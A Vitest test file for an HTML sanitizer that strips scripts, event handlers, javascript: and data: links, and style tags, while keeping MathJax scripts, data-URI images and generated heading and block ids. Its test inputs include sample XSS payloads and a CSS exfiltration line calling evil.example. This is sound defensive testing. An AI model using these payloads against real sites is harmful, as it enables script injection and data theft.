import { describe, it, expect } from "vitest";
import { sanitizeMateriHtml } from "./sanitizeMateri";

describe("sanitizeMateriHtml", () => {
  it("strips plain <script> tags (no type attribute)", () => {
    const out = sanitizeMateriHtml(
      '<p>hello</p><script>alert("xss")</script>',
      "s1",
    );
    expect(out).not.toContain("<script");
    expect(out).not.toContain("alert(");
  });

  it("strips scripts with a non-mathjax type", () => {
    const out = sanitizeMateriHtml(
      '<script type="text/javascript">alert(1)</script>',
      "s1",
    );
    expect(out).not.toContain("<script");
  });

  it("keeps MathJax script tags (type=math/tex)", () => {
    const out = sanitizeMateriHtml(
      '<script type="math/tex">E=mc^2</script>',
      "s1",
    );
    expect(out).toContain('type="math/tex"');
    expect(out).toContain("E=mc^2");
  });

  it("strips inline event handler attributes (onerror, onclick, etc.)", () => {
    const out = sanitizeMateriHtml(
      '<img src="x.png" onerror="alert(1)"><div onclick="alert(2)">hi</div>',
      "s1",
    );
    expect(out).not.toContain("onerror");
    expect(out).not.toContain("onclick");
  });

  it("strips javascript: URLs from links", () => {
    const out = sanitizeMateriHtml(
      '<a href="javascript:alert(1)">click me</a>',
      "s1",
    );
    expect(out).not.toContain("javascript:");
  });

  it("forces rel=noopener noreferrer on target=_blank links, regardless of author-supplied rel", () => {
    const withoutRel = sanitizeMateriHtml(
      '<a href="https://example.com" target="_blank">link</a>',
      "s1",
    );
    expect(withoutRel).toContain('rel="noopener noreferrer"');

    const withDifferentRel = sanitizeMateriHtml(
      '<a href="https://example.com" target="_blank" rel="author">link</a>',
      "s1",
    );
    expect(withDifferentRel).toContain('rel="noopener noreferrer"');
  });

  it("does not add rel to links without target=_blank", () => {
    const out = sanitizeMateriHtml(
      '<a href="https://example.com">link</a>',
      "s1",
    );
    expect(out).not.toContain("rel=");
  });

  it("only allows color and text-align in the style attribute", () => {
    const out = sanitizeMateriHtml(
      '<p style="color: red; text-align: center; position: fixed; top: 0;">hi</p>',
      "s1",
    );
    expect(out).toContain("color");
    expect(out).toContain("text-align");
    expect(out).not.toContain("position");
    expect(out).not.toContain("fixed");
  });

  it("allows the textarea tag through (used for polaris-viz sandboxed content)", () => {
    const out = sanitizeMateriHtml(
      '<textarea class="polaris-viz">&lt;html&gt;&lt;/html&gt;</textarea>',
      "s1",
    );
    expect(out).toContain("<textarea");
    expect(out).toContain('class="polaris-viz"');
  });

  it("assigns a stable id to h2/h3 headings that lack one", () => {
    const out = sanitizeMateriHtml("<h2>Intro</h2><h3>Details</h3>", "my-slug");
    // hCount is a single shared counter across h2 and h3, in document order.
    expect(out).toMatch(/<h2 id="heading-my-slug-h2-0">/);
    expect(out).toMatch(/<h3 id="heading-my-slug-h3-1">/);
  });

  it("preserves an existing heading id instead of overwriting it", () => {
    const out = sanitizeMateriHtml('<h2 id="custom-id">Intro</h2>', "my-slug");
    expect(out).toContain('id="custom-id"');
  });

  it("adds noteable-block class + id to p, li, and blockquote", () => {
    const out = sanitizeMateriHtml(
      "<p>text</p><ul><li>item</li></ul><blockquote>quote</blockquote>",
      "s2",
    );
    // blockCount is a single shared counter across p/li/blockquote, in
    // document order.
    expect(out).toMatch(/<p id="block-s2-p-0" class="noteable-block">/);
    expect(out).toMatch(/<li id="block-s2-li-1" class="noteable-block">/);
    expect(out).toMatch(/<blockquote id="block-s2-bq-2" class="noteable-block">/);
  });

  it("increments block ids independently across multiple elements", () => {
    const out = sanitizeMateriHtml("<p>a</p><p>b</p><p>c</p>", "s3");
    expect(out).toContain('id="block-s3-p-0"');
    expect(out).toContain('id="block-s3-p-1"');
    expect(out).toContain('id="block-s3-p-2"');
  });

  it("keeps base64 data: URI image sources instead of stripping src", () => {
    // Regression test: sanitize-html's default allowedSchemes don't include
    // "data", so without an explicit allowedSchemesByTag override, the src
    // attribute silently disappeared while the <img> tag itself survived
    // (common breakage when pasting DOCX-to-HTML conversions with embedded
    // base64 images).
    const out = sanitizeMateriHtml(
      '<img src="data:image/png;base64,iVBORw0KGgo=" alt="diagram">',
      "s1",
    );
    expect(out).toContain('src="data:image/png;base64,iVBORw0KGgo="');
    expect(out).toContain('alt="diagram"');
  });

  it("still allows normal http(s) image sources", () => {
    const out = sanitizeMateriHtml(
      '<img src="https://example.com/x.png" alt="x">',
      "s1",
    );
    expect(out).toContain('src="https://example.com/x.png"');
  });

  it("strips data: URIs from links (only images may use data:)", () => {
    const out = sanitizeMateriHtml(
      '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>',
      "s1",
    );
    expect(out).not.toContain("data:text/html");
  });

  it("strips <style> tags entirely, including their raw CSS content", () => {
    // Regression test: <style> was previously in allowedTags with no
    // filtering of its inner content at all — arbitrary CSS (including
    // attribute-selector-based exfiltration techniques) passed through
    // byte-for-byte. It's now dropped like any other disallowed tag, and
    // via nonTextTags its inner text is discarded too (not left behind as
    // unwrapped plain text).
    const out = sanitizeMateriHtml(
      '<style>body{background:url(https://evil.example/leak)}</style><p>hi</p>',
      "s1",
    );
    expect(out).not.toContain("<style");
    expect(out).not.toContain("evil.example");
    expect(out).not.toContain("background:url");
  });
});
